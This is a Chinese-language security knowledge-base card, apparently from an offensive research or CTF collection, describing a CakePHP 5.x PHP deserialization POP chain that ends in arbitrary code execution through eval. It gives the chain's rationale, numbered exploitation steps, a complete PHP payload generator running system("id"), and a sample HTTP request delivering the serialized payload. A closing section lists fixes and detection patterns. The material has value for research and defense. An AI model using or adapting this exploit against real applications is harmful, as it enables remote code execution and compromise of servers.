---
id: web-php-deserialization-cakephp5-rejectedpromise-response-rewind-mockclass-eval
title: CakePHP 5.x 反序列化中转变体：RejectedPromise 拼接触发 Cake\Http\Response::__toString，stream->rewind() 调入 Table::__call → BehaviorRegistry → MockClass eval
type: scenario
domain: web
path: web/php/deserialization
technique: cakephp5-response-rewind-bridge-pop-chain
tags:
- php
- deserialization
- pop-chain
- cakephp
- react-promise
- response
- magic-methods
- destruct
- tostring
- call
- eval
- phpunit
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-12'
updated: '2026-12-12'
verification:
  verified_by: V1091
  verified_at: '2026-12-12T22:20:45+08:00'
  notes: 已对照原文与9张图核对：RejectedPromise::__destruct 拼接 reason 触发 __toString、Cake\Http\Response::__toString 的 stream->rewind() 落 Table::__call、BehaviorRegistry::call 经可控 _methodMap/_loaded 调 MockClass::generate 的 eval，图01-09 与 PoC 一致（图08 调试为 __tostring 键，对应既有关联卡路径；图09 挑战环境 flag 未录入）。dedup_review 核对成立：与 web-php-deserialization-cakephp5-rejectedpromise-behaviorregistry-mockclass-eval 为同 source/sink 但中转不同（Response/rewind vs ConstTypeNode/__tostring、无需 phpstan 包），属独立变体，--force 合理。文中赛事名与 flag 均未进入卡片。未运行 PoC。
url: /docs/web/php/deserialization/web-php-deserialization-cakephp5-rejectedpromise-response-rewind-mockclass-eval/
draft: false
kb_aliases:
- CakePHP 5 Response 中转链
- RejectedPromise 触发 Response __toString
- stream rewind __call
- BehaviorRegistry rewind 映射
- CakePHP 5 POP 链变体
- MockClass generate eval
---

## 一句话结论

CakePHP 5.x 反序列化链在找不到 PHPStan `ConstTypeNode` 这类中转发器时，可改用 CakePHP 核心自带的 `Cake\Http\Response` 作中转：`React\Promise\Internal\RejectedPromise::__destruct()` 把 `$reason` 拼进字符串触发 `Response::__toString()`，其方法体 `$this->stream->rewind()` 会对可控的 `stream` 调用不存在的方法 `rewind`，落入 `Cake\ORM\Table::__call` → `BehaviorRegistry::call('rewind')` → 攻击者定义的 `_methodMap`/`_loaded` 把空参调用导向 `PHPUnit\Framework\MockObject\Generator\MockClass::generate()`，最终 `eval($this->classCode)` 执行任意 PHP。

## 原理

- **source 不变**：`RejectedPromise::__destruct()` 在未处理拒绝时执行 `'Unhandled promise rejection with ' . $this->reason` 与 `error_log($message)`；字符串拼接强制把对象 `$reason` 转字符串，调用其 `__toString()`。`Symfony\Process::__destruct` 在 5.x 已被 `__wakeup` throw 堵死，`RejectedPromise` 是可用的替代入口。
- **中转选用 Cake 核心类**：`Cake\Http\Response::__toString()` 的实现是 `$this->stream->rewind(); return $this->stream->getContents();`。把 `stream` 设为一个没有 `rewind()` 方法的对象（如 `Cake\ORM\Table`），PHP 会调用该对象的 `__call('rewind', [])`——字符串化动作直接被转换成一个方法调用，不需要另一个“转发 __toString”的中间类（如 PHPStan 的 `ConstTypeNode`），因此依赖里不需要 phpstan/phpdoc-parser。
- **__call 到任意方法调用**：`Cake\ORM\Table::__call($method, $args)` 检查 `_behaviors->hasMethod($method)`，命中则 `_behaviors->call($method, $args)`；`BehaviorRegistry::call()` 先 `strtolower($method)`，再从攻击者可控的 `$_methodMap` 取 `[behavior, callMethod]`、从 `$_loaded` 取目标对象，执行 `$this->_loaded[$behavior]->{$callMethod}(...$args)`。`$_methodMap` 与 `$_loaded` 均为反序列化可赋值属性，等于任意对象任意方法调用原语；`__call` 传入的 `$args` 为空数组，因此目标方法必须无参。
- **为什么 key 是 rewind**：`Response::__toString` 调用的方法名固定为 `rewind`，所以 `_methodMap` 需写成 `"rewind" => ["MockClass", "generate"]`（`call()` 内会 `strtolower`，大小写不敏感）；这与 ConstTypeNode 变体里 `__call('__tostring')` 的键名不同，是两条变体在 PoC 上的主要差异。
- **sink**：`MockClass::generate()` 无参，方法体 `if (!class_exists($this->mockName, false)) { eval($this->classCode); ... }`；`mockName` 取一个不存在的类名即可保证进入 `eval`，`classCode` 为任意 PHP 代码。
- **成立前提**：目标引入 CakePHP 5.x（含 `Cake\Http\Response`）、react/promise（`RejectedPromise`）与 phpunit 的 `MockClass`（或功能等价的零参 eval gadget），且存在可控 `unserialize()` 入口、无 `allowed_classes` 白名单。

## 触发条件

- 应用存在攻击者可控的反序列化入口（请求参数、缓存、队列、session 等）。
- classpath 含 CakePHP 5.x 的 `Cake\Http\Response` 与 `Cake\ORM\Table`/`BehaviorRegistry`、react/promise 的 `RejectedPromise`、phpunit 的 `MockClass`（composer 依赖或 dev 依赖被部署进环境）。
- 目标未对 `unserialize` 做类白名单/签名校验；`eval` 未被 `disable_functions` 禁用。
- 目标版本为 5.x（本篇环境为 5.1.4；旧 3.x/4.x 走 Symfony Process 历史链，不必用本条）。

## 利用步骤

1. 确认入口可控与上述类可用；`RejectedPromise::__destruct` 是自动触发点，无需显式调用。
2. 构造对象图：`RejectedPromise->reason = Cake\Http\Response`；`Response->stream = Cake\ORM\Table`；`Table->_behaviors = BehaviorRegistry`。
3. 配置 `BehaviorRegistry`：`_methodMap = ["rewind" => ["MockClass", "generate"]]`，`_loaded = ["MockClass" => <MockClass 实例>]`。
4. 配置 `MockClass`：`mockName` 取不存在的类名，`classCode` 为任意 PHP 代码（命令执行/读文件）。
5. `serialize` 后 Base64 提交；`unserialize` 结束析构时：拼接 `reason` → `Response::__toString` → `stream->rewind()` → `Table::__call('rewind')` → `BehaviorRegistry::call` → `MockClass::generate` → `eval`。
6. 若 `MockClass` 不在 autoload，替换 `_methodMap` 目标为其它无参 eval/system gadget；若 `Response` 不可用，改用 `ConstTypeNode` 中转（见关联卡）。

## PoC

```php
<?php
namespace Cake\Core;
abstract class ObjectRegistry { protected array $_loaded = []; }

namespace Cake\ORM;
class Table {
    protected $_behaviors;
    public function __construct($obj) { $this->_behaviors = $obj; }
}
use Cake\Core\ObjectRegistry;
class BehaviorRegistry extends ObjectRegistry {
    protected array $_methodMap = [];
    public function __construct($obj) {
        $this->_methodMap = ["rewind" => ["MockClass", "generate"]];
        $this->_loaded = ["MockClass" => $obj];
    }
}

namespace PHPUnit\Framework\MockObject\Generator;
class MockClass {
    private string $mockName;
    private string $classCode;
    public function __construct(string $classCode, string $mockName) {
        $this->classCode = $classCode;
        $this->mockName  = $mockName;
    }
}

namespace Cake\Http;
class Response {
    private $stream;
    public function __construct($obj) { $this->stream = $obj; }
}

namespace React\Promise\Internal;
class RejectedPromise {
    private $reason;
    private $handled = false;
    public function __construct($obj) { $this->reason = $obj; }
}

namespace {
    $mock  = new \PHPUnit\Framework\MockObject\Generator\MockClass('system("id");', "114514");
    $reg   = new \Cake\ORM\BehaviorRegistry($mock);
    $table = new \Cake\ORM\Table($reg);
    $resp  = new \Cake\Http\Response($table);
    $pop   = new \React\Promise\Internal\RejectedPromise($resp);
    echo base64_encode(serialize($pop));
}
```

```http
POST /unserialize-entry HTTP/1.1
Content-Type: application/x-www-form-urlencoded

data=<base64(serialize($pop))>
```

## 变体与关联

- 同链另一中转（依赖 phpstan/phpdoc-parser）：`ConstTypeNode::__toString()` 转发 `constExpr->__toString()`，利用 Table 没有 `__toString` 落入 `__call('__tostring')`，见 `[[web-php-deserialization-cakephp5-rejectedpromise-behaviorregistry-mockclass-eval]]`；本卡的差异是中转类为 Cake 核心 `Response`、`__call` 方法名为 `rewind`、无需 phpstan 包。
- 历史版本：3.x ≤3.9.6 / 4.x ≤4.2.3 走 `Symfony\Process::__destruct` 入口，sink 为 `ServerShell::main` 的 `system` 或 `CallbackStatement::fetch` 的 callback，见 `[[web-php-deserialization-cakephp3-4-process-behaviorregistry-rce]]`；5.x 的 Process 被 `__wakeup` 封死。
- 变体：任何 `__toString()` 中调用可控对象方法的类都可替代 `Response` 作中转；sink 侧可换其它零参且把可控属性当代码/命令执行的方法。
- 边界：需要可控反序列化入口与相应依赖；`allowed_classes` 白名单、签名校验、`disable_functions` 或类被裁剪会使链条失效。

## 检测与防御

- 修复：不要对不可信输入 `unserialize()`，改用 JSON；必须反序列化时使用 `allowed_classes` 白名单并只允许值类型。
- 加固：生产环境 `composer install --no-dev` 去除 phpunit 等 gadget 面；`disable_functions` 覆盖 `eval`/`system`；对序列化数据做 HMAC 签名。
- 检测：请求体出现 `O:` 序列化串且类名含 `RejectedPromise`/`Cake\Http\Response`/`BehaviorRegistry`/`MockClass`；反序列化后进程出现 `eval` 行为或异常栈含 `MockClass::generate`；审计 `__destruct` 拼接属性、`__toString` 内调用可控对象方法、`ObjectRegistry` 动态方法调用三处代码。
